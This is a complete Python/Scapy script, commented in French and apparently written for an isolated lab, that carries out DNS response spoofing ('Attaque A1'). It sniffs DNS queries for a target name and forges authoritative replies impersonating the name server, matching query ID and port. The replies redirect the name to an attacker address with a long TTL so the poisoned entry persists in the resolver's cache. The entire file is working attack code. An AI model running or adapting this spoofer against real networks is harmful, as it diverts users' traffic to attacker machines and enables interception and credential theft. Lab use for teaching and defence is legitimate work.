#!/usr/bin/env python3
# poison.py — Attaque A1 : usurpation de reponse DNS (empoisonnement de cache)
# Laboratoire isole uniquement. Noms et adresses fictifs.
from scapy.all import sniff, send, IP, IPv6, UDP, DNS, DNSQR, DNSRR

CIBLE  = "www.entreprise.lab."   # le nom qu'on usurpe
FAUSSE = "10.53.1.66"            # fausse adresse = la machine attaquant (cote br-lan)
NS1_V4 = "10.53.0.31"            # on se fait passer pour ns1
NS1_V6 = "fd00:53:0::31"
IFACE  = "eth1"                  # cote br-dns
TTL    = 86400                   # TTL long : la fausse reponse reste longtemps en cache

def est_question_cible(pkt):
    if not pkt.haslayer(DNS):
        return False
    d = pkt[DNS]
    if d.qr != 0 or d.qdcount < 1:          # doit etre une QUESTION
        return False
    if pkt[DNSQR].qtype != 1:               # on ne vise que les requetes A (adresse IPv4)
        return False
    nom = pkt[DNSQR].qname.decode(errors="ignore").lower()
    return nom == CIBLE.lower()

def forger(pkt):
    d = pkt[DNS]
    # on reconstruit une reponse en se faisant passer pour ns1, vers le resolveur
    if pkt.haslayer(IP):
        ip = IP(src=NS1_V4, dst=pkt[IP].src)
    else:
        ip = IPv6(src=NS1_V6, dst=pkt[IPv6].src)
    rep = (ip /
           UDP(sport=53, dport=pkt[UDP].sport) /
           DNS(id=d.id, qr=1, aa=1, rd=d.rd, qd=pkt[DNSQR],
               an=DNSRR(rrname=pkt[DNSQR].qname, type="A", ttl=TTL, rdata=FAUSSE)))
    send(rep, iface=IFACE, verbose=0)
    print(f"[+] Fausse reponse envoyee : {CIBLE} -> {FAUSSE}  (id={d.id}, port={pkt[UDP].sport})")

def traiter(pkt):
    if est_question_cible(pkt):
        print(f"[*] Question du resolveur reperee pour {CIBLE}")
        forger(pkt)

print(f"=== Attaque A1 : {CIBLE} -> {FAUSSE} ===")
print(f"Ecoute sur {IFACE}...")
sniff(iface=IFACE, filter="udp port 53", prn=traiter, store=0)
